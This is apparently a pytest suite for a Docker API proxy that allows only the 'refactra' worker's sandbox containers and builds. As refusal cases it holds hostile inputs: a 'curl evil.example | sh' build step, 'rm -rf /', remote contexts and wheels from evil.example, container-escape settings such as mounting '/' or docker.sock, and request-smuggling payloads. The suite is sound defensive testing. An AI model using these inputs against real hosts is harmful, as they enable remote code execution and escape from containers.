import asyncio
import gc
import gzip
import io
import json
import os
import socket
import tarfile
from pathlib import Path

import pytest

from refactra import docker_proxy as proxy

HEX = "a" * 64


def policy(tmp_path, runtime="runsc"):
    return proxy.Policy((Path(os.path.realpath(tmp_path)),), runtime)


def request(method, target, body=b"", headers=()):
    return proxy.Request(method, target, "HTTP/1.1", list(headers), body)


def sandbox(tmp_path, **changes):
    """A create request shaped like the worker's own sandbox containers."""
    config = {
        "Image": "refactra-backend:local",
        "User": "10001:10001",
        "Labels": {"org.refactra.role": "git"},
        "HostConfig": {
            "ReadonlyRootfs": True,
            "CapDrop": ["ALL"],
            "SecurityOpt": ["no-new-privileges", "seccomp=builtin"],
            "NetworkMode": "none",
            "Runtime": "runsc",
            "Memory": 512 * 1024**2,
            "NanoCpus": 1_000_000_000,
            "PidsLimit": 64,
            "Tmpfs": {"/tmp": "rw,noexec,nosuid,size=64m"},
            "Mounts": [{"Type": "bind", "Source": str(tmp_path), "Target": "/workspace"}],
        },
    }
    host_changes = changes.pop("host", {})
    config.update(changes)
    config["HostConfig"].update(host_changes)
    return request("POST", "/v1.51/containers/create?name=refactra-x", json.dumps(config).encode())


def decide(req, tmp_path):
    proxy.decide(req, policy(tmp_path))
    return req


@pytest.mark.parametrize(
    ("method", "target"),
    [
        ("HEAD", "/_ping"),
        ("GET", "/v1.51/version"),
        ("GET", "/v1.51/info"),
        ("GET", "/v1.51/containers/json?all=1&filters=%7B%7D"),
        ("GET", "/v1.51/containers/refactra-git-1/json"),
        ("GET", "/v1.51/images/refactra-backend:local/json"),
        ("POST", "/v1.51/containers/abc123/attach?stream=1&stdin=1"),
        ("POST", "/v1.51/containers/abc123/start"),
        ("POST", "/v1.51/containers/abc123/wait?condition=removed"),
        ("DELETE", "/v1.51/containers/refactra-archive-1?force=1"),
        ("POST", f"/v1.51/images/sha256:{HEX}/tag?repo=refactra-python-base&tag={HEX}"),
        # Newer docker commands send the repository's full name.
        (
            "POST",
            f"/v1.51/images/sha256:{HEX}/tag?repo=docker.io%2Flibrary%2Frefactra-python-base"
            f"&tag={HEX}",
        ),
    ],
)
def test_the_worker_s_own_requests_are_allowed(tmp_path, method, target):
    decide(request(method, target), tmp_path)


def test_a_sandbox_container_is_allowed(tmp_path):
    decide(sandbox(tmp_path), tmp_path)
    decide(sandbox(tmp_path, host={"NetworkMode": "bridge"}), tmp_path)  # Git's GitHub calls.
    limits = [{"Name": "fsize", "Hard": 2**30, "Soft": 2**30}, {"Name": "core"}]
    decide(sandbox(tmp_path, host={"Ulimits": limits}), tmp_path)


def test_docker_gets_only_the_settings_that_carry_a_checked_value(tmp_path):
    # What docker 28 and 29 send for a sandbox container, and a setting of some later version.
    endpoint = {"IPAMConfig": None, "Links": None, "MacAddress": "", "GwPriority": 0}
    request = sandbox(
        tmp_path,
        Hostname="",
        Tty=False,
        AttachStdout=True,
        Volumes={},
        OnBuild=None,
        SomeLaterSetting=[],
        NetworkingConfig={"EndpointsConfig": {"default": endpoint}},
        host={
            "Binds": None,
            "LogConfig": {"Type": "none", "Config": {}},
            "RestartPolicy": {"Name": "no", "MaximumRetryCount": 0},
            "ConsoleSize": [0, 0],
            "Privileged": False,
            "ShmSize": 0,
            "MemorySwap": 512 * 1024**2,
            "MemorySwappiness": -1,
            "MaskedPaths": [],
            "Init": True,
        },
    )
    expected = json.loads(sandbox(tmp_path, AttachStdout=True).body)
    expected["HostConfig"] |= {
        "LogConfig": {"Type": "none"},
        "MemorySwap": 512 * 1024**2,
        "Init": True,
        "Ulimits": [],
    }
    expected["HostConfig"]["Mounts"][0]["Source"] = os.path.realpath(tmp_path)
    assert json.loads(decide(request, tmp_path).body) == expected
    # No body goes along with any other request.
    started = decide(request_with_body("POST", "/v1.51/containers/abc/start", b"{}"), tmp_path)
    assert started.body == b""


def request_with_body(method, target, body):
    return request(method, target, body, [("Content-Type", "application/x-www-form-urlencoded")])


@pytest.mark.parametrize(
    "changes",
    [
        {"host": {"Privileged": True}},
        {"host": {"CapAdd": ["SYS_ADMIN"]}},
        {"host": {"CapDrop": []}},
        {"host": {"ReadonlyRootfs": False}},
        {"host": {"SecurityOpt": ["seccomp=unconfined", "no-new-privileges"]}},
        {"host": {"SecurityOpt": ["seccomp=builtin"]}},
        {"host": {"NetworkMode": "host"}},
        {"host": {"Runtime": "runc"}},
        {"host": {"PidMode": "host"}},
        {"host": {"IpcMode": "host"}},
        {"host": {"Devices": [{"PathOnHost": "/dev/sda"}]}},
        {"host": {"PortBindings": {"80/tcp": [{"HostPort": "80"}]}}},
        {"host": {"Binds": ["/:/host"]}},
        {"host": {"Memory": 0}},
        {"host": {"Memory": 64 * 1024**3}},
        {"host": {"PidsLimit": -1}},
        {"host": {"Mounts": [{"Type": "bind", "Source": "/", "Target": "/host"}]}},
        {"host": {"Mounts": [{"Type": "bind", "Source": "/var/run/docker.sock", "Target": "/s"}]}},
        {
            "host": {
                "Mounts": [{"Type": "volume", "Source": "refactra_postgres_data", "Target": "/d"}]
            }
        },
        {"User": ""},
        {"User": "root"},
        {"User": "0:0"},
        {"User": "00"},
        {"User": "+0"},
        {"User": "0x0"},
        {"User": "010001"},
        {"User": "10001:0"},
        {"User": "10001:"},
        {"User": "refactra"},
        {"User": "4294967296"},
        {"Image": "alpine:latest"},
        {"Labels": None},
        {"Labels": {"org.refactra.instance": "x"}},
        {"Labels": {"org.refactra.role": "git", "com.docker.compose.project": "refactra"}},
        {"Volumes": {"/data": {}}},
        {"privileged": True},
        {"SomeLaterSetting": "value"},
        {"NetworkingConfig": {"EndpointsConfig": {"refactra_default": {}}}},
        {"NetworkingConfig": {"EndpointsConfig": {"none": {"IPAddress": "10.0.0.1"}}}},
        # Docker reads these as HostConfig, Binds and Privileged.
        {"hostConfig": {"Privileged": True}},
        {"host": {"binds": ["/:/host"]}},
        {"host": {"Bind\u017f": ["/:/host"]}},
        {"host": {"privileged": True}},
        {"host": {"CapDrop": ["ALL", "CHOWN"]}},
        {"host": {"ReadonlyRootfs": 1}},
        {"host": {"Annotations": {"dev.gvisor.flag.debug": "true"}}},
        {"host": {"MaskedPaths": ["/x"]}},
        {"host": {"ReadonlyPaths": ["/x"]}},
        {"host": {"LogConfig": {"Type": "syslog"}}},
        {"host": {"LogConfig": {"Type": "none", "Config": {"syslog-address": "udp://x"}}}},
        {"host": {"RestartPolicy": {"Name": "always"}}},
        {"host": {"CgroupParent": "/"}},
        {"host": {"ExtraHosts": ["github.com:10.0.0.1"]}},
        {"host": {"MemorySwap": -1}},
        {"host": {"MemorySwappiness": 100}},
        {"host": {"PidsLimit": True}},
        {"host": {"Ulimits": [{"Name": "fsize", "Hard": -1, "Soft": -1}]}},
        {"host": {"Ulimits": [{"Name": "nofile", "Hard": 64, "Soft": 128}]}},
        {"host": {"Ulimits": [{"Name": "memlock", "Hard": 64, "Soft": 64}]}},
        {"host": {"Tmpfs": {"/tmp": "rw,exec,size=64m"}}},
        {"host": {"Tmpfs": {"/app": "rw,size=64m"}}},
        {"host": {"Mounts": [{"Type": "tmpfs", "Target": "/x"}]}},
    ],
)
def test_anything_beyond_the_sandbox_shape_is_refused(tmp_path, changes):
    with pytest.raises(proxy.Denied):
        decide(sandbox(tmp_path, **changes), tmp_path)


@pytest.mark.parametrize(
    "options",
    [
        {"BindOptions": {"Propagation": "rshared"}},
        {"BindOptions": {"CreateMountpoint": True}},
        {"VolumeOptions": {"DriverConfig": {"Name": "local"}}},
        {"source": "/"},
    ],
)
def test_mount_options_the_worker_does_not_use_are_refused(tmp_path, options):
    mount = {"Type": "bind", "Source": str(tmp_path), "Target": "/x", "ReadOnly": True}
    decide(sandbox(tmp_path, host={"Mounts": [mount]}), tmp_path)
    with pytest.raises(proxy.Denied):
        decide(sandbox(tmp_path, host={"Mounts": [mount | options]}), tmp_path)


@pytest.mark.parametrize(
    "edit",
    [
        lambda body: body.replace(b'"User":', b'"User": "0", "User":'),
        lambda body: body.replace(b'"ReadonlyRootfs":', b'"readonlyrootfs": 0, "ReadonlyRootfs":'),
        lambda body: body + b"{}",
        lambda body: body.decode().encode("utf-16"),
        lambda body: b"[" * 100_000,
        lambda body: b"[]",
    ],
)
def test_settings_that_can_be_read_in_two_ways_are_refused(tmp_path, edit):
    create = sandbox(tmp_path)
    create.body = edit(create.body)
    with pytest.raises(proxy.Denied):
        decide(create, tmp_path)


def test_a_known_caller_runs_containers_only_as_itself_or_the_sandbox_user(tmp_path):
    for user, allowed in (("10001:10001", True), ("997:996", True), ("70:70", False)):
        create = sandbox(tmp_path, User=user)
        create.caller = (997, 996)
        if allowed:
            decide(create, tmp_path)
        else:
            with pytest.raises(proxy.Denied):
                decide(create, tmp_path)


def test_a_symlink_out_of_an_allowed_folder_is_refused(tmp_path):
    link = tmp_path / "escape"
    try:
        link.symlink_to(Path(os.path.realpath(tmp_path)).anchor)
    except OSError:
        pytest.skip("Creating symlinks needs privileges on this system.")
    mount = [{"Type": "bind", "Source": str(link), "Target": "/x"}]
    with pytest.raises(proxy.Denied):
        decide(sandbox(tmp_path, host={"Mounts": mount}), tmp_path)


@pytest.mark.parametrize(
    ("method", "target"),
    [
        ("POST", "/v1.51/containers/abc/exec"),
        ("PUT", "/v1.51/containers/abc/archive?path=/"),
        ("GET", "/v1.51/containers/abc/archive?path=/etc"),
        ("POST", "/v1.51/images/create?fromImage=alpine"),
        ("POST", "/v1.51/session"),
        ("POST", "/v1.51/grpc"),
        ("DELETE", "/v1.51/images/refactra-backend:local"),
        ("POST", "/v1.51/volumes/create"),
        ("POST", "/v1.51/networks/create"),
        ("POST", "/v1.51/plugins/pull"),
        ("POST", f"/v1.51/images/sha256:{HEX}/tag?repo=refactra-backend&tag=local"),
        ("POST", "/v1.51/images/alpine/tag?repo=refactra-python-base&tag=" + HEX),
        ("POST", f"/v1.51/images/sha256:{HEX}/tag?repo=refactra-python-base"),
        ("POST", "/v1.51/containers/prune"),
        ("GET", "/v1.51/containers/abc/logs?stdout=1"),
        ("GET", "/v1.51/images/../containers/abc/json"),
        ("POST", "/v1.51/containers/abc/start?checkpoint=x&checkpoint-dir=/var/lib/refactra"),
        ("POST", "/v1.51/containers/abc/wait?condition=next-exit&condition=removed"),
    ],
)
def test_every_other_docker_request_is_refused(tmp_path, method, target):
    with pytest.raises(proxy.Denied):
        decide(request(method, target), tmp_path)


LOCK = f"x==1 --hash=sha256:{HEX}\n".encode()


def build_context(
    dockerfile: str, extra: dict[str, bytes] | None = None, lock: bytes = LOCK
) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as archive:
        for name, data in {
            "Dockerfile": dockerfile.encode(),
            "requirements.lock": lock,
        }.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
        for name, data in (extra or {}).items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


LOCKED_WHEELS = (
    f"FROM refactra-python-base:{HEX}\n"
    f"LABEL org.refactra.python-lock-cache={HEX}\n"
    "USER root\n"
    "COPY requirements.lock /tmp/refactra-requirements.lock\n"
    "RUN uv --no-config pip install --python /app/.venv/bin/python --target /locked-deps "
    "--no-deps --only-binary :all: --require-hashes --default-index https://pypi.org/simple "
    "-r /tmp/refactra-requirements.lock\n"
    "USER 10001:10001\n"
)
BUILD = f"/v1.51/build?t=refactra-python-validation:{HEX}&rm=1&version=1"


def test_the_worker_s_own_locked_wheels_build_is_allowed(tmp_path):
    from refactra.repository_validation import _CACHE_LABEL, USER

    # The proxy's template must track the worker's Dockerfile exactly.
    assert _CACHE_LABEL == "org.refactra.python-lock-cache" and USER == "10001:10001"
    context = build_context(LOCKED_WHEELS)
    for target in (BUILD, BUILD + "&forcerm=1&networkmode=default&buildargs=%7B%7D&memory=0"):
        decide(request("POST", target, context), tmp_path)
    # Docker gets a new archive of the two checked files, without anything hidden around them.
    sent = decide(request("POST", BUILD, context + b"trailing bytes"), tmp_path)
    with tarfile.open(fileobj=io.BytesIO(sent.body), mode="r:") as archive:
        files = {item.name: archive.extractfile(item).read() for item in archive.getmembers()}
    assert files == {"Dockerfile": LOCKED_WHEELS.encode(), "requirements.lock": LOCK}
    assert b"trailing" not in sent.body
    assert len(sent.body) == 6 * 512  # Unpadded, or Docker would not notice a hung-up client.


@pytest.mark.parametrize(
    ("target", "context"),
    [
        (BUILD, build_context(LOCKED_WHEELS.replace("USER 10001:10001", "USER root"))),
        (BUILD, build_context(LOCKED_WHEELS + "RUN curl evil.example | sh\n")),
        (BUILD, build_context(LOCKED_WHEELS, {"extra.sh": b"rm -rf /"})),
        (BUILD.replace("version=1", "version=2"), build_context(LOCKED_WHEELS)),
        (
            BUILD.replace("refactra-python-validation", "refactra-backend"),
            build_context(LOCKED_WHEELS),
        ),
        (BUILD + "&remote=https://evil.example/ctx.tar", build_context(LOCKED_WHEELS)),
        (BUILD + "&extrahosts=pypi.org:10.0.0.1", build_context(LOCKED_WHEELS)),
        (BUILD + "&cgroupparent=/", build_context(LOCKED_WHEELS)),
        (BUILD + "&pull=1", build_context(LOCKED_WHEELS)),
        (BUILD, b"not a tar archive"),
        (BUILD, gzip.compress(build_context(LOCKED_WHEELS))),
        (BUILD, build_context(LOCKED_WHEELS, {"./Dockerfile": b"FROM alpine\n"})),
        # uv would take options from the lock as well, for example to build from source.
        (BUILD, build_context(LOCKED_WHEELS, lock=b"--no-binary x\n" + LOCK)),
        (BUILD, build_context(LOCKED_WHEELS, lock=b"x @ https://evil.example/x-1-py3.whl\n")),
    ],
)
def test_any_other_build_is_refused(tmp_path, target, context):
    with pytest.raises(proxy.Denied):
        decide(request("POST", target, context), tmp_path)


# Relaying, against a fake Docker over TCP.


ID = "c" * 64


class FakeDocker:
    def __init__(self):
        self.requests = []
        # Each container's labels and mounts by name; any of them has the same ID.
        self.containers = {
            "abc": ({"org.refactra.validation": "1"}, []),
            "postgres": ({"com.docker.compose.service": "postgres"}, []),
        }
        self.hung_up = asyncio.Event()

    def look_up(self, path: str) -> bytes:
        if path.startswith("/v1.51/containers/json"):
            listed = [{"Id": ID, "Labels": labels} for labels, _ in self.containers.values()]
            return b"HTTP/1.1 200 OK\r\n\r\n" + json.dumps(listed).encode()
        name = path.split("/")[2]
        if name not in self.containers:
            return b'HTTP/1.1 404 Not Found\r\n\r\n{"message":"No such container: gone"}'
        labels, mounts = self.containers[name]
        found = {"Id": ID, "Config": {"Labels": labels}, "HostConfig": {"Mounts": mounts}}
        return b"HTTP/1.1 200 OK\r\n\r\n" + json.dumps(found).encode()

    async def handle(self, reader, writer):
        head = await reader.readuntil(b"\r\n\r\n")
        lines = head.decode().split("\r\n")
        if lines[0].endswith("HTTP/1.0"):  # The proxy's own question.
            writer.write(self.look_up(lines[0].split(" ")[1]))
            writer.close()
            return
        headers = dict(line.split(": ", 1) for line in lines[1:] if ": " in line)
        body = await reader.readexactly(int(headers.get("Content-Length", "0")))
        self.requests.append((lines[0], headers, body))
        if "Upgrade" in headers:
            writer.write(b"HTTP/1.1 101 UPGRADED\r\nConnection: Upgrade\r\nUpgrade: tcp\r\n\r\n")
            data = await reader.read()  # Until the client half-closes.
            gc.collect()  # The proxy must still hold the connection that waits for this answer.
            writer.write(data.upper())
        elif "/build" in lines[0]:
            await reader.read()  # Works until the proxy hangs up.
            self.hung_up.set()
        elif "/containers/create" in lines[0]:
            writer.write(b"HTTP/1.1 201 Created\r\nTransfer-Encoding: chunked\r\n\r\n"
                         b"7\r\n{\"Id\":1\r\n1\r\n}\r\n0\r\n\r\n")  # fmt: skip
        else:
            writer.write(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK")
        await writer.drain()
        writer.close()


async def started(tmp_path):
    docker = FakeDocker()
    upstream = await asyncio.start_server(docker.handle, "127.0.0.1", 0)
    upstream_port = upstream.sockets[0].getsockname()[1]
    server = await proxy.serve(
        "tcp://127.0.0.1:0", f"tcp://127.0.0.1:{upstream_port}", policy(tmp_path)
    )
    port = server.sockets[0].getsockname()[1]
    return docker, upstream, server, port


async def exchange(port, payload: bytes, half_close=False) -> bytes:
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    writer.write(payload)
    if half_close:
        writer.write_eof()
    await writer.drain()
    response = await asyncio.wait_for(reader.read(), 5)
    writer.close()
    return response


def test_requests_are_relayed_and_refusals_never_reach_docker(tmp_path):
    async def scenario():
        docker, upstream, server, port = await started(tmp_path)
        async with upstream, server:
            ping = await exchange(
                port, b"GET /_ping HTTP/1.1\r\nHost: docker\r\nConnection: close\r\n\r\n"
            )
            assert ping.startswith(b"HTTP/1.1 200 OK") and ping.endswith(b"OK")
            refused = await exchange(
                port, b"POST /v1.51/containers/abc/exec HTTP/1.1\r\nHost: d\r\n\r\n"
            )
            assert refused.startswith(b"HTTP/1.1 403 Forbidden") and b"not needed" in refused
            assert len(docker.requests) == 1

            # A chunked body is checked whole, then sent on with a length; a chunked reply passes.
            body = sandbox(tmp_path, host={"Binds": None}).body
            chunked = (b"POST /v1.51/containers/create HTTP/1.1\r\nHost: d\r\n"
                       b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
                       + f"{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n")  # fmt: skip
            created = await exchange(port, chunked)
            assert created.startswith(b"HTTP/1.1 201") and b'{"Id":1' in created
            line, headers, forwarded = docker.requests[-1]
            assert line == "POST /v1.51/containers/create HTTP/1.1"
            assert headers["Content-Length"] == str(len(forwarded))
            assert forwarded == decide(sandbox(tmp_path), tmp_path).body != body
            assert "Transfer-Encoding" not in headers

            # Every request on a kept-alive connection is checked, not just the first.
            both = (b"GET /_ping HTTP/1.1\r\nHost: d\r\n\r\n"
                    b"POST /v1.51/containers/abc/exec HTTP/1.1\r\nHost: d\r\n\r\n")  # fmt: skip
            count = len(docker.requests)
            await exchange(port, both)
            assert len(docker.requests) == count + 1

    asyncio.run(scenario())


def test_an_attached_stream_is_relayed_both_ways_after_the_upgrade(tmp_path):
    async def scenario():
        docker, upstream, server, port = await started(tmp_path)
        async with upstream, server:
            attach = (b"POST /v1.51/containers/abc/attach?stream=1&stdin=1 HTTP/1.1\r\nHost: d\r\n"
                      b"Connection: Upgrade\r\nUpgrade: tcp\r\n\r\nzip bytes")  # fmt: skip
            response = await exchange(port, attach, half_close=True)
            assert response.startswith(b"HTTP/1.1 101 UPGRADED")
            assert response.endswith(b"ZIP BYTES")  # Half-close let the reply come back.
            assert docker.requests[0][1]["Upgrade"] == "tcp"

    asyncio.run(scenario())


@pytest.mark.parametrize(
    ("method", "action"),
    [
        ("GET", "/json"),
        ("POST", "/start"),
        ("POST", "/attach?stream=1"),
        ("POST", "/wait"),
        ("POST", "/kill?signal=KILL"),
        ("POST", "/resize?h=24&w=80"),
        ("DELETE", "?force=1"),
    ],
)
def test_only_sandbox_containers_can_be_used(tmp_path, method, action):
    async def scenario():
        docker, upstream, server, port = await started(tmp_path)

        async def ask(name):
            line = f"{method} /v1.51/containers/{name}{action} HTTP/1.1\r\n"
            return await exchange(port, f"{line}Host: d\r\nConnection: close\r\n\r\n".encode())

        async with upstream, server:
            assert (await ask("postgres")).startswith(b"HTTP/1.1 403")
            # Docker's own answer about a container it does not know: callers rely on it.
            missing = await ask("gone")
            assert missing.startswith(b"HTTP/1.1 404 Not Found")
            assert missing.endswith(b'{"message":"No such container: gone"}')
            assert docker.requests == []
            await ask("abc")
            # Sent on with the full ID, so the name cannot be given to another container.
            assert docker.requests[0][0] == f"{method} /v1.51/containers/{ID}{action} HTTP/1.1"

    asyncio.run(scenario())


def test_the_container_list_holds_only_sandbox_containers(tmp_path):
    async def scenario():
        docker, upstream, server, port = await started(tmp_path)
        async with upstream, server:
            answer = await exchange(port, b"GET /v1.51/containers/json?all=1 HTTP/1.1\r\n\r\n")
            listed = json.loads(answer.partition(b"\r\n\r\n")[2])
            assert [item["Labels"] for item in listed] == [{"org.refactra.validation": "1"}]

    asyncio.run(scenario())


def test_a_mount_replaced_by_a_link_is_refused_at_the_start(tmp_path):
    async def scenario():
        docker, upstream, server, port = await started(tmp_path)
        folder = tmp_path / "work"
        folder.mkdir()
        mounts = [{"Type": "bind", "Source": os.path.realpath(folder), "Target": "/workspace"}]
        docker.containers["abc"] = ({"org.refactra.role": "git"}, mounts)
        start = b"POST /v1.51/containers/abc/start HTTP/1.1\r\nConnection: close\r\n\r\n"
        async with upstream, server:
            assert (await exchange(port, start)).startswith(b"HTTP/1.1 200")
            folder.rmdir()
            try:
                folder.symlink_to(tmp_path.anchor)
            except OSError:
                pytest.skip("Creating symlinks needs privileges on this system.")
            assert (await exchange(port, start)).startswith(b"HTTP/1.1 403")

    asyncio.run(scenario())


def test_docker_stops_when_the_client_hangs_up(tmp_path, monkeypatch):
    monkeypatch.setattr(proxy, "CLIENT_CHECK_SECONDS", 0.01)

    async def scenario():
        docker, upstream, server, port = await started(tmp_path)
        async with upstream, server:
            context = build_context(LOCKED_WHEELS)
            _, writer = await asyncio.open_connection("127.0.0.1", port)
            head = f"POST {BUILD} HTTP/1.1\r\nContent-Length: {len(context)}\r\n\r\n"
            writer.write(head.encode() + context)
            await writer.drain()
            await asyncio.sleep(0.2)
            assert docker.requests and not docker.hung_up.is_set()
            writer.close()  # As when the worker kills a docker build that takes too long.
            await asyncio.wait_for(docker.hung_up.wait(), 5)

    asyncio.run(scenario())


@pytest.mark.skipif(not hasattr(socket, "SO_PEERCRED"), reason="Requires Linux.")
def test_the_caller_is_known_on_a_unix_socket(tmp_path):
    async def scenario():
        docker, upstream, server, _ = await started(tmp_path)
        address = f"tcp://127.0.0.1:{upstream.sockets[0].getsockname()[1]}"
        path = str(tmp_path / "docker.sock")
        unix = await proxy.serve(f"unix://{path}", address, policy(tmp_path))
        async with upstream, server, unix:
            for user, status in (("70:70", b"403"), ("10001:10001", b"201")):
                body = sandbox(tmp_path, User=user).body
                reader, writer = await asyncio.open_unix_connection(path)
                head = b"POST /v1.51/containers/create HTTP/1.1\r\nConnection: close\r\n"
                writer.write(head + f"Content-Length: {len(body)}\r\n\r\n".encode() + body)
                assert (await reader.read()).startswith(b"HTTP/1.1 " + status)
                writer.close()

    asyncio.run(scenario())


@pytest.mark.parametrize(
    "payload",
    [
        b"NONSENSE\r\n\r\n",
        b"GET /_ping HTTP/1.1\r\nX-A: b\n\nGET /v1.51/images/json HTTP/1.1\n\n\r\n\r\n",
        b"GET /_ping HTTP/1.1\r\nX-A: b\rX-B: c\r\n\r\n",
        b"GET /_ping HTTP/1.1\r\nX-A: \0\r\n\r\n",
        b"GET /_ping\x0bx HTTP/1.1\r\n\r\n",
        b"GET /_ping HTTP/1.1\r\nContent-Length: 0\r\nContent-Length: 5\r\n\r\nhello",
        b"GET /_ping HTTP/1.1\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
        b"GET /_ping HTTP/1.1\r\nTransfer-Encoding: gzip, chunked\r\n\r\n0\r\n\r\n",
        b"GET /_ping HTTP/1.1\r\nTransfer-Encoding: chunked\r\n\r\n-5\r\n\r\n",
        b"GET http://docker/_ping HTTP/1.1\r\n\r\n",
    ],
)
def test_malformed_requests_get_400(tmp_path, payload):
    async def scenario():
        docker, upstream, server, port = await started(tmp_path)
        async with upstream, server:
            response = await exchange(port, payload)
            assert response.startswith(b"HTTP/1.1 400")
            assert docker.requests == []

    asyncio.run(scenario())


def test_docker_gets_a_request_written_anew(tmp_path):
    async def scenario():
        docker, upstream, server, port = await started(tmp_path)
        async with upstream, server:
            tag = f"/v1.51/images/sha256:{HEX}/tag?repo=refactra%2Dpython-base&tag={HEX}&x="
            head = f"POST {tag} HTTP/1.1\r\nHost: d\r\nX-Registry-Auth: a\r\nContent-Length: 10"
            form = "Content-Type: application/x-www-form-urlencoded\r\nConnection: close"
            await exchange(port, f"{head}\r\n{form}\r\n\r\nrepo=other".encode())
            line, headers, body = docker.requests[0]
            expected = f"/v1.51/images/sha256:{HEX}/tag?repo=refactra-python-base&tag={HEX}"
            assert line == f"POST {expected} HTTP/1.1"
            assert headers == {"Host": "docker", "Connection": "close", "Content-Length": "0"}
            assert body == b""

    asyncio.run(scenario())


def test_the_sandbox_labels_are_the_ones_the_worker_sets():
    from refactra.repository_validation import CONTAINER_LABEL

    assert proxy.is_sandbox({CONTAINER_LABEL: "1", f"{CONTAINER_LABEL}.instance": "x"})
    assert not proxy.is_sandbox({f"{CONTAINER_LABEL}.instance": "x"})
    assert not proxy.is_sandbox(None)
